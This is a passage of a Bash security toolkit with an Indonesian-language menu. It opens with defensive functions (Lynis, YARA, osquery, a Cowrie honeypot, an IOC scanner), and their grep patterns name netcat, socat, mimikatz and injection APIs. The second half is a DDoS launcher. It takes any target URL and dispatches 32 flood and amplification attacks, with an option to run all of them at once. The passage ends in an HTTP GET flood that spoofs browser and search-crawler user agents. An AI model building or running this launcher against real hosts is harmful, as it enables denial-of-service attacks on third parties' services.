run_lynis_audit() {
    banner
    header "LYNIS — Security Auditing"
    echo ""
    install_if_missing "lynis" 2>/dev/null
    echo -e "${YELLOW}Running Lynis security audit...${NC}"
    lynis audit system --quick 2>&1 | tail -40
    echo ""
    echo -e "${GREEN}Full report: /var/log/lynis-report.dat${NC}"
    pause
}

run_yara_scan() {
    banner
    header "YARA — Malware Scanner"
    echo ""
    install_if_missing "yara" 2>/dev/null
    echo -ne "${GREEN}[->]${NC} Path to scan: "
    read -r yara_path
    echo -ne "${GREEN}[->]${NC} Path to YARA rules (default: /usr/share/yara-rules): "
    read -r yara_rules
    [[ -z "$yara_path" ]] && { warning "Batal"; return; }
    [[ -z "$yara_rules" ]] && yara_rules="/usr/share/yara-rules"
    if [[ -d "$yara_rules" ]]; then
        echo -e "${YELLOW}Scanning with YARA...${NC}"
        shopt -s nullglob
        for rule in "$yara_rules"/*.yar "$yara_rules"/*.yara; do
            [[ -f "$rule" ]] && yara -r "$rule" "$yara_path" 2>/dev/null | head -20
        done
        shopt -u nullglob
    else
        echo -e "${YELLOW}No YARA rules found. Download default rules? (y/N): ${NC}"
        read -r dl_rules
        [[ "$dl_rules" == "y" || "$dl_rules" == "Y" ]] && {
            git clone https://github.com/YARA-Rules/rules.git /tmp/yara-rules 2>/dev/null
            sudo cp -r /tmp/yara-rules/* /usr/share/yara-rules/ 2>/dev/null
            echo -e "${GREEN}Rules downloaded. Run again.${NC}"
        }
    fi
    pause
}

run_osquery_scan() {
    banner
    header "OSQUERY — System Inventory"
    echo ""
    install_if_missing "osquery" 2>/dev/null
    if command -v osqueryi &>/dev/null; then
        echo -e "${YELLOW}Running osquery system queries...${NC}"
        echo ""
        echo -e "${GREEN}[1] Processes${NC}"
        osqueryi "SELECT pid,name,path,cmdline FROM processes LIMIT 20;" 2>/dev/null
        echo ""
        echo -e "${GREEN}[2] Network connections${NC}"
        osqueryi "SELECT pid,fd,socket,remote_address,remote_port FROM process_open_sockets WHERE remote_port != 0 LIMIT 20;" 2>/dev/null
        echo ""
        echo -e "${GREEN}[3] Users${NC}"
        osqueryi "SELECT uid,username,shell,last from users;" 2>/dev/null
        echo ""
        echo -e "${GREEN}[4] Cron tabs${NC}"
        osqueryi "SELECT * FROM crontab;" 2>/dev/null
        echo ""
        echo -e "${GREEN}[5] Listening ports${NC}"
        osqueryi "SELECT pid,port,protocol,address FROM listening_ports;" 2>/dev/null
        echo ""
        echo -e "${GREEN}[6] Kernel modules${NC}"
        osqueryi "SELECT name,size,status FROM kernel_modules;" 2>/dev/null | head -20
        echo ""
        echo -e "${GREEN}[7] Startup items${NC}"
        osqueryi "SELECT * FROM startup_items;" 2>/dev/null
    else
        warning "osquery not installed"
    fi
    pause
}

run_honeypot_setup() {
    banner
    header "HONEYPOT — Cowrie SSH Honeypot"
    echo ""
    echo -e "${YELLOW}Setting up Cowrie SSH Honeypot...${NC}"
    echo ""
    echo -e "${GREEN}[1]${NC} Install Cowrie"
    echo -e "${GREEN}[2]${NC} Start Cowrie"
    echo -e "${GREEN}[3]${NC} Stop Cowrie"
    echo -e "${GREEN}[4]${NC} View logs"
    echo -e "${GREEN}[5]${NC} View status"
    echo ""
    echo -ne "${GREEN}[->]${NC} Pilih: "
    read -r honeypot_act

    local cowrie_dir="/opt/cowrie"
    case $honeypot_act in
        1)
            echo -e "${YELLOW}Installing Cowrie...${NC}"
            install_if_missing "git" 2>/dev/null
            install_if_missing "python3-virtualenv" 2>/dev/null
            sudo git clone https://github.com/cowrie/cowrie.git "$cowrie_dir" 2>/dev/null
            cd "$cowrie_dir" && python3 -m virtualenv cowrie-env 2>/dev/null
            source "$cowrie_dir/cowrie-env/bin/activate" && pip install -r "$cowrie_dir/requirements.txt" 2>/dev/null
            cp "$cowrie_dir/etc/cowrie.cfg.dist" "$cowrie_dir/etc/cowrie.cfg" 2>/dev/null
            echo -e "${GREEN}Cowrie installed at $cowrie_dir${NC}"
            echo -e "${GREEN}SSH honeypot akan listen di port 2222 (default)${NC}"
            ;;
        2)
            if [[ -d "$cowrie_dir" ]]; then
                cd "$cowrie_dir" && source cowrie-env/bin/activate && bin/cowrie start 2>&1
                echo -e "${GREEN}Cowrie started on port 2222${NC}"
            else
                warning "Cowrie belum di-install. Pilih opsi 1 dulu"
            fi
            ;;
        3)
            if [[ -d "$cowrie_dir" ]]; then
                cd "$cowrie_dir" && source cowrie-env/bin/activate && bin/cowrie stop 2>&1
            fi
            ;;
        4)
            if [[ -d "$cowrie_dir/var/log/cowrie" ]]; then
                tail -50 "$cowrie_dir/var/log/cowrie/cowrie.log" 2>/dev/null
            else
                warning "No logs found"
            fi
            ;;
        5)
            if [[ -d "$cowrie_dir" ]]; then
                cd "$cowrie_dir" && source cowrie-env/bin/activate && bin/cowrie status 2>&1
            else
                warning "Cowrie not installed"
            fi
            ;;
    esac
    pause
}

run_ioc_scanner() {
    banner
    header "IOC SCANNER — Threat Intelligence"
    echo ""
    echo -e "${YELLOW}Indicators of Compromise Scanner${NC}"
    echo ""
    echo "  1) Scan for known malware hashes"
    echo "  2) Scan for suspicious IP connections"
    echo "  3) Scan for suspicious file names"
    echo "  4) Check process anomalies"
    echo "  5) Run full IOC scan"
    echo ""
    echo -ne "${GREEN}[->]${NC} Pilih: "
    read -r ioc_choice

    case $ioc_choice in
        1)
            echo -e "${YELLOW}Scanning file hashes...${NC}"
            find /bin /usr/bin /sbin /usr/sbin -type f -exec sha256sum {} \; 2>/dev/null | head -20
            echo -e "${YELLOW}Compare with known malware hashes:${NC}"
            echo "  https://virustotal.com"
            echo "  https://www.hybrid-analysis.com"
            ;;
        2)
            echo -e "${YELLOW}Checking active connections...${NC}"
            ss -tunap 2>/dev/null | grep -v "127.0.0.1\|::1\|0.0.0.0" | head -20
            echo ""
            echo -e "${YELLOW}Checking known malicious IPs (via threat feed)...${NC}"
            curl -s "https://feeds.abuse.ch/ransomware/ransomwarefeed.csv" 2>/dev/null | head -5 || echo -e "${RED}[-] Cannot fetch feed${NC}"
            ;;
        3)
            echo -e "${YELLOW}Scanning suspicious files...${NC}"
            find /tmp /dev/shm /var/tmp -type f \( -name "*.exe" -o -name "*.dll" -o -name "*.vbs" -o -name "*.ps1" \) 2>/dev/null
            find / -type f -name "mimikatz*" -o -name "nc.exe" -o -name "plink.exe" 2>/dev/null
            ;;
        4)
            echo -e "${YELLOW}Checking process anomalies...${NC}"
            ps aux 2>/dev/null | awk '$3 > 50.0 {print "[HIGH CPU] " $0}' | head -10
            ps aux 2>/dev/null | grep -i "nc\|ncat\|socat\|proxy\|tunnel\|reverse" | grep -v grep
            ;;
        5)
            echo -e "${YELLOW}Running full IOC scan...${NC}"
            local ioc_report="$BH_DIR/output/ioc_scan_$(date +%Y%m%d).txt"
            echo "IOC Scan Report - $(date)" > "$ioc_report"
            echo "===========================================" >> "$ioc_report"
            echo "" >> "$ioc_report"
            echo "[Suspicious Processes]" >> "$ioc_report"
            ps aux 2>/dev/null | grep -i "nc\|ncat\|socat\|mimikatz\|powershell.*-enc\|base64" | grep -v grep >> "$ioc_report"
            echo "" >> "$ioc_report"
            echo "[Suspicious Files]" >> "$ioc_report"
            find /tmp /dev/shm -type f -exec ls -la {} \; 2>/dev/null >> "$ioc_report"
            echo "" >> "$ioc_report"
            echo "[Network Connections]" >> "$ioc_report"
            ss -tunap 2>/dev/null >> "$ioc_report"
            echo "" >> "$ioc_report"
            echo "[Listening Ports]" >> "$ioc_report"
            ss -tlnp 2>/dev/null >> "$ioc_report"
            echo "" >> "$ioc_report"
            echo "[Recent Logins]" >> "$ioc_report"
            last -5 2>/dev/null >> "$ioc_report"
            echo "" >> "$ioc_report"
            echo -e "${GREEN}Report: $ioc_report${NC}"
            ;;
    esac
    pause
}

run_threat_intel() {
    banner
    header "THREAT INTELLIGENCE — STIX Feeds"
    echo ""
    echo -e "${YELLOW}Threat Intelligence Feed Aggregator${NC}"
    echo ""
    echo "  1) Fetch latest CVE data"
    echo "  2) Check IP reputation"
    echo "  3) Check domain reputation"
    echo "  4) Check hash reputation"
    echo "  5) Download STIX feed"
    echo ""
    echo -ne "${GREEN}[->]${NC} Pilih: "
    read -r ti_choice

    case $ti_choice in
        1)
            echo -e "${YELLOW}Fetching latest CVEs...${NC}"
            curl -s "https://cve.circl.lu/api/last" 2>/dev/null | python3 -c "
import json,sys
try:
    data = json.load(sys.stdin)
    for cve in data[:10]:
        print(f\"  {cve.get('id', 'N/A')}: {cve.get('summary', '')[:80]}...\")
except: print('Failed to parse CVE data')
" 2>/dev/null || echo -e "${RED}CVE feed unavailable${NC}"
            ;;
        2)
            echo -ne "${GREEN}[->]${NC} IP address: "
            read -r ip_check
            [[ -z "$ip_check" ]] && { warning "Batal"; return; }
            echo -e "${YELLOW}Checking $ip_check...${NC}"
            curl -s "https://ip-api.com/json/$ip_check" 2>/dev/null | python3 -c "
import json,sys
try:
    d = json.load(sys.stdin)
    for k,v in d.items(): print(f'  {k}: {v}')
except: print('Failed')
" 2>/dev/null
            echo ""
            echo -e "${YELLOW}AbuseIPDB check:${NC}"
            echo "  https://www.abuseipdb.com/check/$ip_check"
            ;;
        3)
            echo -ne "${GREEN}[->]${NC} Domain: "
            read -r dom_check
            [[ -z "$dom_check" ]] && { warning "Batal"; return; }
            echo -e "${YELLOW}Checking $dom_check...${NC}"
            dig +short "$dom_check" 2>/dev/null
            echo ""
            host "$dom_check" 2>/dev/null
            echo ""
            curl -s "https://www.virustotal.com/api/v3/domains/$dom_check" -H "x-apikey: " 2>/dev/null | head -5 || echo "VirusTotal API key needed"
            ;;
        4)
            echo -ne "${GREEN}[->]${NC} File hash (MD5/SHA1/SHA256): "
            read -r hash_check
            [[ -z "$hash_check" ]] && { warning "Batal"; return; }
            echo -e "${YELLOW}Checking hash...${NC}"
            echo "  https://www.virustotal.com/gui/search/$hash_check"
            echo "  https://www.hybrid-analysis.com/search?query=$hash_check"
            ;;
        5)
            echo -e "${YELLOW}Downloading STIX feed...${NC}"
            mkdir -p "$BH_DIR/output/threat_feeds"
            echo "  1) AlienVault OTX"
            echo "  2) MITRE ATT&CK"
            echo "  3) CISA Known Exploited Vulns"
            echo ""
            echo -ne "${GREEN}[->]${NC} Pilih: "
            read -r feed_choice
            case $feed_choice in
                1) curl -s "https://otx.alienvault.com/api/v1/indicators/export" -o "$BH_DIR/output/threat_feeds/alienvault.json" 2>/dev/null && echo -e "${GREEN}Downloaded${NC}" || echo -e "${RED}Failed${NC}" ;;
                2) curl -s "https://raw.githubusercontent.com/mitre/cti/master/enterprise-attack/enterprise-attack.json" -o "$BH_DIR/output/threat_feeds/mitre_attack.json" 2>/dev/null && echo -e "${GREEN}Downloaded${NC}" || echo -e "${RED}Failed${NC}" ;;
                3) curl -s "https://www.cisa.gov/sites/default/files/feeds/known_exploited_vulnerabilities.json" -o "$BH_DIR/output/threat_feeds/cisa_kev.json" 2>/dev/null && echo -e "${GREEN}Downloaded${NC}" || echo -e "${RED}Failed${NC}" ;;
            esac
            ;;
    esac
    pause
}

run_malware_analysis() {
    banner
    header "MALWARE ANALYSIS — Static & Dynamic"
    echo ""
    echo -ne "${GREEN}[->]${NC} Path file: "
    read -r mal_file
    [[ -z "$mal_file" || ! -f "$mal_file" ]] && { warning "File not found"; return; }

    echo ""
    echo -e "${YELLOW}Analyzing: $mal_file${NC}"
    echo ""

    echo -e "${CYAN}╔═══════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║${NC}  ${BOLD}${YELLOW}STATIC ANALYSIS${NC}                                    ${CYAN}║${NC}"
    echo -e "${CYAN}╚═══════════════════════════════════════════════════╝${NC}"
    echo ""

    echo -e "${GREEN}[1] File type${NC}"
    file "$mal_file"
    echo ""

    echo -e "${GREEN}[2] File size${NC}"
    ls -lh "$mal_file"
    echo ""

    echo -e "${GREEN}[3] Hashes${NC}"
    echo "  MD5:    $(md5sum "$mal_file" 2>/dev/null | awk '{print $1}')"
    echo "  SHA1:   $(sha1sum "$mal_file" 2>/dev/null | awk '{print $1}')"
    echo "  SHA256: $(sha256sum "$mal_file" 2>/dev/null | awk '{print $1}')"
    echo ""

    echo -e "${GREEN}[4] Strings analysis${NC}"
    strings "$mal_file" 2>/dev/null | grep -i "http\|https\|\.onion\|password\|token\|api_key\|secret\|key\|function\|shell\|cmd\|exec\|eval\|base64" | sort -u | head -30
    echo ""

    echo -e "${GREEN}[5] ELF/PE analysis${NC}"
    if file "$mal_file" | grep -qi "elf"; then
        readelf -h "$mal_file" 2>/dev/null | head -10
        echo ""
        objdump -t "$mal_file" 2>/dev/null | grep -i "shell\|exec\|connect\|socket\|reverse\|bind" | head -10
    elif file "$mal_file" | grep -qi "pe\|exe\|dll"; then
        echo -e "${YELLOW}PE file detected. Use 'wine' or 'pedump' for deeper analysis${NC}"
        which pedump &>/dev/null && pedump "$mal_file" 2>/dev/null | head -20
    fi
    echo ""

    echo -e "${GREEN}[6] Embedded URLs/IPs${NC}"
    strings "$mal_file" 2>/dev/null | grep -Eo "(http|https)://[^/\"']+" | sort -u | head -20
    strings "$mal_file" 2>/dev/null | grep -Eo "[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}" | sort -u | head -20

    echo ""
    echo -e "${GREEN}[7] Suspicious indicators${NC}"
    strings "$mal_file" 2>/dev/null | grep -qi "VMProtect\|UPX\|ASPack\|Themida\|Enigma\|vmp\|armadillo" && echo -e "${RED}[!] Packed/Protected binary${NC}" || echo -e "${GREEN}[+] No packer detected${NC}"
    strings "$mal_file" 2>/dev/null | grep -qi "CreateRemoteThread\|VirtualAllocEx\|WriteProcessMemory\|NtCreateThreadEx" && echo -e "${RED}[!] Process injection APIs found${NC}"

    local mal_report="$BH_DIR/output/malware_analysis_$(basename "$mal_file").txt"
    {
        echo "Malware Analysis Report - $(date)"
        echo "File: $mal_file"
        echo "==========================================="
        echo "Type: $(file "$mal_file")"
        echo "Size: $(ls -lh "$mal_file" | awk '{print $5}')"
        echo "MD5: $(md5sum "$mal_file" | awk '{print $1}')"
        echo "SHA256: $(sha256sum "$mal_file" | awk '{print $1}')"
        echo ""
        echo "Suspicious Strings:"
        strings "$mal_file" 2>/dev/null | grep -i "http\|https\|\.onion\|password\|token\|api_key\|secret\|key\|shell\|cmd\|exec\|eval\|base64" | sort -u | head -50
    } > "$mal_report"
    echo -e "${GREEN}Report saved: $mal_report${NC}"
    pause
}

# ══════════════════════════════════════════════════════════════
# BLUE TEAM MENU — Defense & Hardening Tools
# ══════════════════════════════════════════════════════════════
show_blue_team_menu() {
    while true; do
        banner
        header " BLUE TEAM — Defense Tools "
        echo ""
        echo -e "${GREEN}  ┌─────────────────────────────────────────────┐${NC}"
        echo -e "${GREEN}  │${NC}  ${BOLD}${WHITE}BLUE TEAM TOOLS${NC}                            ${GREEN}│${NC}"
        echo -e "${GREEN}  │${NC}                                             ${GREEN}│${NC}"
        echo -e "${GREEN}  │${NC}  ${BOLD}${BLUE}[1]${NC} Lynis — System security audit          ${GREEN}│${NC}"
        echo -e "${GREEN}  │${NC}  ${BOLD}${BLUE}[2]${NC} YARA — Malware pattern scanner         ${GREEN}│${NC}"
        echo -e "${GREEN}  │${NC}  ${BOLD}${BLUE}[3]${NC} Osquery — System inventory query       ${GREEN}│${NC}"
        echo -e "${GREEN}  │${NC}  ${BOLD}${BLUE}[4]${NC} Honeypot — Cowrie SSH honeypot         ${GREEN}│${NC}"
        echo -e "${GREEN}  │${NC}  ${BOLD}${BLUE}[5]${NC} IOC — Indicators of Compromise scan    ${GREEN}│${NC}"
        echo -e "${GREEN}  │${NC}                                             ${GREEN}│${NC}"
        echo -e "${GREEN}  │${NC}  ${BOLD}${RED}[0]${NC} BACK${NC} — Kembali ke menu utama           ${GREEN}│${NC}"
        echo -e "${GREEN}  └─────────────────────────────────────────────┘${NC}"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r bt_choice

        case $bt_choice in
            1) run_lynis_audit ;;
            2) run_yara_scan ;;
            3) run_osquery_scan ;;
            4) run_honeypot_setup ;;
            5) run_ioc_scanner ;;
            0) break ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

# ══════════════════════════════════════════════════════════════
# THREAT INTEL MENU — IOC & Threat Intelligence
# ══════════════════════════════════════════════════════════════
show_threat_intel_menu() {
    run_threat_intel
}

# ══════════════════════════════════════════════════════════════
# DDOS — Full DDoS Attack Module — ALL LAYERS
# ══════════════════════════════════════════════════════════════
run_ddos() {
    banner
    header " DDOS — Full Layers Attack"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL (contoh: https://target.com): "
    read -r ddos_target
    [[ -z "$ddos_target" ]] && { warning "Batal"; pause; return; }

    local ddos_proto="http" ddos_port=80 ddos_host="" ddos_path="/"
    if [[ "$ddos_target" =~ ^(https?)://([^:/]+)(:([0-9]+))?(/.*)?$ ]]; then
        ddos_proto="${BASH_REMATCH[1]}"
        ddos_host="${BASH_REMATCH[2]}"
        local p="${BASH_REMATCH[4]}"
        ddos_path="${BASH_REMATCH[5]:-/}"
        [[ -n "$p" ]] && ddos_port="$p" || { [[ "$ddos_proto" == "https" ]] && ddos_port=443 || ddos_port=80; }
    else
        ddos_host="$ddos_target"
    fi

    echo ""
    echo -e "${YELLOW}[+] Target:${NC} $ddos_host  |  ${YELLOW}Port:${NC} $ddos_port  |  ${YELLOW}Proto:${NC} $ddos_proto"
    echo ""

    echo -ne "${GREEN}[→]${NC} Thread per method (default 50, 0 = max): "
    read -r ddos_threads
    [[ -z "$ddos_threads" || "$ddos_threads" == "0" ]] && ddos_threads=50

    trap 'echo ""; echo -e "${RED}[!] DDoS dihentikan! Kembali ke menu...${NC}"; kill $(jobs -rp) 2>/dev/null; sleep 0.5; trap - INT; return' INT

    local ddos_running=true
    while $ddos_running; do
        printf "${RED}  │${NC}  ${BOLD}%-42s${NC} ${RED}│${NC}\n" "DDOS — $ddos_threads thread"
        echo -e "${RED}  │${NC}                                             ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ── L7 APPLICATION ──                       ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  1. HTTP GET FLOOD — GET massal          ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  2. HTTP POST FLOOD — POST random data   ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  3. SLOWLORIS — Slow headers             ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  4. SLOW READ — Slow read attack         ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  5. HASH DOS — Hash collision            ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  6. SSL EXHAUST — SSL handshake          ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  7. HTTP/2 RAPID RESET — H2 reset flood  ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  8. HTTP PIPELINE — Pipeline flood       ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  9. WEBSOCKET FLOOD — WS flood           ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  10. APACHE KILLER — Range header        ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  11. XML-RPC FLOOD — WP pingback         ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  12. DNS FLOOD — DNS query flood         ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}                                             ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ── L4 TRANSPORT ──                         ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  13. SYN FLOOD — TCP SYN flood           ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  14. ACK FLOOD — TCP ACK flood           ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  15. RST FLOOD — TCP RST flood           ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  16. FIN FLOOD — TCP FIN flood           ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  17. PSH FLOOD — TCP PSH flood           ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  18. TCP WINDOW — TCP window attack      ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  19. UDP FLOOD — UDP packet flood        ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  20. LAND ATTACK — Spoofed SYN           ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  21. SOCKET FLOOD — Raw socket flood     ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  22. MSSQL RCE — MSSQL RCE flood         ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}                                             ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ── L3 NETWORK ──                           ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  23. ICMP FLOOD — Ping flood             ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  24. SMURF ATTACK — ICMP broadcast       ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  25. FRAGGLE — UDP chargen flood         ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  26. NTP AMP — NTP amplification         ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  27. SNMP AMP — SNMP amplification       ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  28. SSDP AMP — SSDP amplification       ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  29. DNS AMP — DNS amplification         ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  30. CHARGEN AMP — Chargen amp           ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  31. MEMCACHED AMP — Memcached amp       ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}  32. GRE FLOOD — GRE tunnel flood        ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}                                             ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${GREEN}  33. ALL METHODS — Gas semua layer!      ${NC} ${RED}│${NC}"
        echo -e "${RED}  │${NC}                                             ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${YELLOW}  0.  BACK — Stop & kembali               ${NC} ${RED}│${NC}"
        echo -e "${RED}  └─────────────────────────────────────────────┘${NC}"

        echo -ne "${RED}[>]${NC} Pilih: "
        read -r dm

                case $dm in
                    1) _run_http_get "$ddos_proto" "$ddos_host" "$ddos_port" "$ddos_path" "$ddos_threads" ;;
                    2) _run_http_post "$ddos_proto" "$ddos_host" "$ddos_port" "$ddos_path" "$ddos_threads" ;;
                    3) _run_slowloris "$ddos_host" "$ddos_port" "$ddos_threads" ;;
                    4) _run_slow_read "$ddos_host" "$ddos_port" "$ddos_threads" ;;
                    5) _run_hash_dos "$ddos_proto" "$ddos_host" "$ddos_port" "$ddos_threads" ;;
                    6) _run_ssl_exhaust "$ddos_host" "$ddos_port" "$ddos_threads" ;;
                    7) _run_h2_rapid_reset "$ddos_host" "$ddos_port" "$ddos_path" "$ddos_threads" ;;
                    8) _run_http_pipeline "$ddos_host" "$ddos_port" "$ddos_path" "$ddos_threads" ;;
                    9) _run_websocket_flood "$ddos_host" "$ddos_port" "$ddos_path" "$ddos_threads" ;;
                    10) _run_apache_killer "$ddos_host" "$ddos_port" "$ddos_threads" ;;
                    11) _run_xmlrpc_flood "$ddos_proto" "$ddos_host" "$ddos_port" "$ddos_path" "$ddos_threads" ;;
                    12) _run_dns_flood "$ddos_host" "$ddos_threads" ;;
                    13) _run_syn_flood "$ddos_host" "$ddos_port" "$ddos_threads" ;;
                    14) _run_ack_flood "$ddos_host" "$ddos_port" "$ddos_threads" ;;
                    15) _run_rst_flood "$ddos_host" "$ddos_port" "$ddos_threads" ;;
                    16) _run_fin_flood "$ddos_host" "$ddos_port" "$ddos_threads" ;;
                    17) _run_psh_flood "$ddos_host" "$ddos_port" "$ddos_threads" ;;
                    18) _run_tcp_window "$ddos_host" "$ddos_port" "$ddos_threads" ;;
                    19) _run_udp_flood "$ddos_host" "$ddos_threads" ;;
                    20) _run_land_attack "$ddos_host" "$ddos_port" "$ddos_threads" ;;
                    21) _run_socket_flood "$ddos_host" "$ddos_port" "$ddos_threads" ;;
                    22) _run_mssql_rce "$ddos_host" "$ddos_port" "$ddos_threads" ;;
                    23) _run_icmp_flood "$ddos_host" "$ddos_threads" ;;
                    24) _run_smurf_attack "$ddos_host" "$ddos_threads" ;;
                    25) _run_fraggle "$ddos_host" "$ddos_threads" ;;
                    26) _run_ntp_amp "$ddos_host" "$ddos_threads" ;;
                    27) _run_snmp_amp "$ddos_host" "$ddos_threads" ;;
                    28) _run_ssdp_amp "$ddos_host" "$ddos_threads" ;;
                    29) _run_dns_amp "$ddos_host" "$ddos_threads" ;;
                    30) _run_chargen_amp "$ddos_host" "$ddos_threads" ;;
                    31) _run_memcached_amp "$ddos_host" "$ddos_threads" ;;
                    32) _run_gre_flood "$ddos_host" "$ddos_port" "$ddos_threads" ;;
                    33)
                        echo ""
                        echo -e "${GREEN}[✓] SEMUA METHOD BERJALAN! Ctrl+C untuk stop.${NC}"
                        echo -e "${YELLOW}    Log: tail -f /tmp/fsociety_ddos_*.log${NC}"
                        echo ""
                        _run_http_get "$ddos_proto" "$ddos_host" "$ddos_port" "$ddos_path" "$ddos_threads" &
                        _run_http_post "$ddos_proto" "$ddos_host" "$ddos_port" "$ddos_path" "$ddos_threads" &
                        _run_slowloris "$ddos_host" "$ddos_port" "$ddos_threads" &
                        _run_slow_read "$ddos_host" "$ddos_port" "$ddos_threads" &
                        _run_hash_dos "$ddos_proto" "$ddos_host" "$ddos_port" "$ddos_threads" &
                        _run_ssl_exhaust "$ddos_host" "$ddos_port" "$ddos_threads" &
                        _run_h2_rapid_reset "$ddos_host" "$ddos_port" "$ddos_path" "$ddos_threads" &
                        _run_http_pipeline "$ddos_host" "$ddos_port" "$ddos_path" "$ddos_threads" &
                        _run_websocket_flood "$ddos_host" "$ddos_port" "$ddos_path" "$ddos_threads" &
                        _run_apache_killer "$ddos_host" "$ddos_port" "$ddos_threads" &
                        _run_xmlrpc_flood "$ddos_proto" "$ddos_host" "$ddos_port" "$ddos_path" "$ddos_threads" &
                        _run_dns_flood "$ddos_host" "$ddos_threads" &
                        _run_syn_flood "$ddos_host" "$ddos_port" "$ddos_threads" &
                        _run_ack_flood "$ddos_host" "$ddos_port" "$ddos_threads" &
                        _run_rst_flood "$ddos_host" "$ddos_port" "$ddos_threads" &
                        _run_fin_flood "$ddos_host" "$ddos_port" "$ddos_threads" &
                        _run_psh_flood "$ddos_host" "$ddos_port" "$ddos_threads" &
                        _run_tcp_window "$ddos_host" "$ddos_port" "$ddos_threads" &
                        _run_udp_flood "$ddos_host" "$ddos_threads" &
                        _run_land_attack "$ddos_host" "$ddos_port" "$ddos_threads" &
                        _run_socket_flood "$ddos_host" "$ddos_port" "$ddos_threads" &
                        _run_mssql_rce "$ddos_host" "$ddos_port" "$ddos_threads" &
                        _run_icmp_flood "$ddos_host" "$ddos_threads" &
                        _run_smurf_attack "$ddos_host" "$ddos_threads" &
                        _run_fraggle "$ddos_host" "$ddos_threads" &
                        _run_ntp_amp "$ddos_host" "$ddos_threads" &
                        _run_snmp_amp "$ddos_host" "$ddos_threads" &
                        _run_ssdp_amp "$ddos_host" "$ddos_threads" &
                        _run_dns_amp "$ddos_host" "$ddos_threads" &
                        _run_chargen_amp "$ddos_host" "$ddos_threads" &
                        _run_memcached_amp "$ddos_host" "$ddos_threads" &
                        _run_gre_flood "$ddos_host" "$ddos_port" "$ddos_threads" &
                        while true; do sleep 1; done
                        ;;
                    0) ddos_running=false; trap - INT; return ;;
                    *) warning "Pilihan gak ada!"; sleep 1 ;;
                esac
    done
    trap - INT
}

# ─── L7: HTTP GET FLOOD ───────────────────────────────────────
_run_http_get() {
    local proto="$1" host="$2" port="$3" path="$4" threads="$5"
    local url="${proto}://${host}:${port}${path}"
    local log="/tmp/fsociety_ddos_http_get.log"
    local ua_list=(
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0"
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15"
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/119.0.0.0"
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) Mobile/15E148"
        "Mozilla/5.0 (Windows NT 10.0; rv:120.0) Gecko/20100101 Firefox/120.0"
        "Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 Mobile Safari/537.36"
        "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
        "Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)"
        "curl/8.4.0"
    )
